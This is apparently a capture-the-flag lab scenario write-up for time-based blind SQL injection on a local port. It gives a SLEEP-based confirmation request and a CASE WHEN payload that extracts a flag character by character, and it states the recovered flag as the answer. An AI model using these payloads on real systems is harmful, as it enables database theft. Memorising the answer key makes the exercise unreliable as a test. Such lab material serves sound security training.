# Scenario 005 — Time-based blind SQL injection

**Port:** 8005 · **Difficulty:** hard · **Mode:** black-box

## Confirmation
Responses are uniform `{"ok":true}`. Detect injection via timing:
```
GET /api/news?id=1+AND+SLEEP(2)
```
Response takes ~2 s.

## Exfiltration
Bit-banging the flag from the `flag` table:
```
GET /api/news?id=1 AND CASE WHEN
  (SELECT unicode(substr(value,1,1)) FROM flag) > 70 THEN SLEEP(2) ELSE 0 END
```
Binary-search each character to recover `FLAG{8a022120080454d6c7825ca9808aed54}`.
A simple Python script can do it in ~30s for the whole flag.
